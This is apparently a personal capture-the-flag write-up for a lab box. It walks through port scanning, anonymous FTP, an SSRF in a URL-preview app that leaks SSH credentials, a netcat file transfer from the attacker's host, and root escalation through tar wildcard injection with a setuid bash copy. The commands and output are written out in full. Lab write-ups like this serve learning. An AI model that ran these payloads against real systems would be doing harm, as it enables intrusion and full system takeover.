Operation_Coldstart.md

`10.113.156.107 volt`


```
`sudo nmap -sS -p- volt`

| PORT   | STATE | SERVICE
|--------|-------|--------
| 21/tcp | open  | ftp
| 22/tcp | open  | ssh
| 80/tcp | open  | http



`nmap -sC -sV -p21,22,80 volt`



| PORT   | STATE | SERVICE | VERSION
|--------|-------|---------|---------

```
21/tcp open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxr-xr-x    2 ftp      ftp          4096 May 09  2026 pub
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 192.168.134.90
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 2
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 76:c2:e9:93:4f:41:b4:55:03:08:31:09:a0:cb:7a:81 (ECDSA)
|_  256 ae:0f:e3:05:d2:d2:87:32:93:a2:37:d8:61:a0:30:d4 (ED25519)
80/tcp open  http    Gunicorn
|_http-server-header: gunicorn
|_http-title: URL Preview - Volt Labs
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```


### ftp - has anonymous login

we got backup.tar.gz

`tar -xvf backup.tar.gz`

```
voltlabs-preview/
voltlabs-preview/requirements.txt
voltlabs-preview/README.md
voltlabs-preview/app.py
```
the app is basically about URL previewing, there is some kestrel.thm allowed, so the app could maybe succumb to some SSRF or just plain cookie change... we'll see

```py
# Only requests targeting an approved internal hostname are forwarded.
# Internal hostname resolves to 127.0.0.1 via /etc/hosts on this box.
ALLOWED_HOSTS = {"kestrel.thm"}
```

then there is some admin stuff

```py
@app.route("/admin/")
@app.route("/admin/<path:p>")
def admin(p="index"):
    if not request.remote_addr.startswith("127."):
        abort(403)
    if p == "notes":
        with open("/opt/voltlabs-preview/admin_notes.txt") as f:
            return "<pre>" + f.read() + "</pre>"
    return "<pre>Volt Labs admin endpoint.</pre>"
```

we would love to read admin_notes.txt, so if we manage to get LFI, we will remember to check this out

### http server - URL preview

```
URL Preview Service

Internal tool. Paste a URL below to preview its contents.
```

we will try some feroxbuster to mix things up today

`feroxbuster -u http://volt`            
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___

there is probably some rate-limiting, as ferox chose to go at 40 requests per second for 30k inputs. confirmed with gobuster raising many errors

nevertheless, it found only /admin, which is actually forbidden though

so manually then...

interesting verbose error for searching https://kestrel.thm

```
Fetch failed: HTTPSConnectionPool(host='kestrel.thm', port=443): Max retries exceeded with url: / (Caused by NewConnectionError("HTTPSConnection(host='kestrel.thm', port=443): Failed to establish a new connection: [Errno 111] Connection refused"))
```

I also tried Preview of http://kestrel.thm

we got full html code of the URL preview service site (weird)

the kestrel.thm entry brings me to think about subdomains, so let's see:  
*note: 167 came up in non-existent 404-like responses*

`gobuster vhost -u http://volt/ -w /usr/share/wordlists/dirb/common.txt --exclude-length 167`

nothing, but good to know

so we have an only valid entry for the URL preview, but..

http://kestrel.thm/admin/ also works

there is basically only a check if there is kestrel.thm and nothing else (the code supports this claim). This is the only actual check, after it passes the allowed hosts list:

```python
r = requests.get(target, timeout=3)
        safe_target = html.escape(target)
        safe_body = r.text.replace("<", "&lt;")
        body = f"""
        <div class="card">
            <h2>Preview of {safe_target}</h2>
            <pre>{safe_body}</pre>
        </div>
        """
        return page("Preview", body)
```

who am I even kidding, let's just abuse the admin function we saw earlier to get Preview of http://kestrel.thm/admin/notes:

```
<pre>=== INTERNAL ===
SSH access for staging:
  user: webdev
  pass: V0ltLabs#summer
- Mara
</pre>
```

welp, THM classics

> webdev@coldstart:~$ `id`  
> uid=1001(webdev) gid=1001(webdev) groups=1001(webdev)

as usual, we cant run sudo - so:

`find / -perm /4000 2>/dev/null`

nothing too suspicious

I was today yrs old, when I found 'info' exists,  
so you can just run `info | grep sys`, instead of using brain to remember

`uname -a`
```
Linux coldstart 6.17.0-1015-aws #15~24.04.1-Ubuntu SMP Thu May  7 17:00:14 UTC 2026 x86_64 x86_64 x86_64 GNU/Linux
```

```
linux is funny:

true - do nothing, successfully

true [ignored command line arguments]

```

wget does not work for some reason, so we will go with netcat

serve file: cat LinEnum.sh| nc -lvnp 9000  
receive file: nc 192.168.134.90 9000 > linenum.sh

so we found some POSIX capabilities, that are nearing root privileges

`/usr/lib/snapd/snap-confine`   cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_setgid,cap_setuid,cap_sys_chroot,cap_sys_ptrace,cap_sys_admin,cap_sys_resource=p

there is a very interesting CVE (race-condition), that I looked at [PoC](https://github.com/songzzzz/cve-2026-8933)

but it does not work in our case, unfortunate.

okay, there is something else

## weird cronjob

```
* * * * * root cd /opt/backups && tar czf /var/backups/uploads.tgz *
```

### why it's important

don't worry, the command will be explained in full, now just some motivation

we can actually write to the directory that it's processing (/opt/backups)

kudos to thm, this is some advanced stuff

so basically the star at the end is the vulnerable part..

### how the star/asterisk (wildcard) works

if there are files a, b, c in the /opt/backups directory,  

tar would do this: `tar czf a b c`

what if the file looks like this --file= ?

tar would do: `tar czf --file=`

that looks exactly like **command-line options...**

wish there was something so we could do **tar czf --execute_command=get_root...**

well, there is, and it's called checkpoints [you don't have to read this but it's short](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)


### important parts of the checkpoints manual

A list of arbitrary actions can be executed at each checkpoint. These actions   include: pausing, displaying textual messages, and **executing arbitrary external   programs**. Actions are defined using the ‘--checkpoint-action’ option.  

**‘--checkpoint-action=action’**

    Execute an action at each checkpoint. 

example: `--checkpoint-action="echo=Hi mom"`


we have to preface it with ‘--checkpoint[=n]’  
this is: After processing how many files, should I fire this checkpoint?

so, with a little bit of deepseek's advice, we get this:

```bash
cd /opt/backups

# 1. Write the payload script (shell.sh)
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > shell.sh
chmod +x shell.sh

# 2. Create the "fake" option files (the second one executes our script)
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'

# 3. After the cronjob triggers, execute this to gain a root shell
webdev@coldstart:/opt/backups$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(webdev) gid=1001(webdev) euid=0(root) egid=0(root) groups=0(root),1001(webdev)
rootbash-5.2# 
```

### what makes this attack possible

```
The cron task includes cd /opt/backups &&, so the * expansion is relative to that directory, which is exactly the precondition for this attack to succeed. 

If it were an absolute path like /opt/backups/*, then --checkpoint would be expanded to /opt/backups/--checkpoint=1, and tar would no longer treat it as an option, and the attack would fail
```
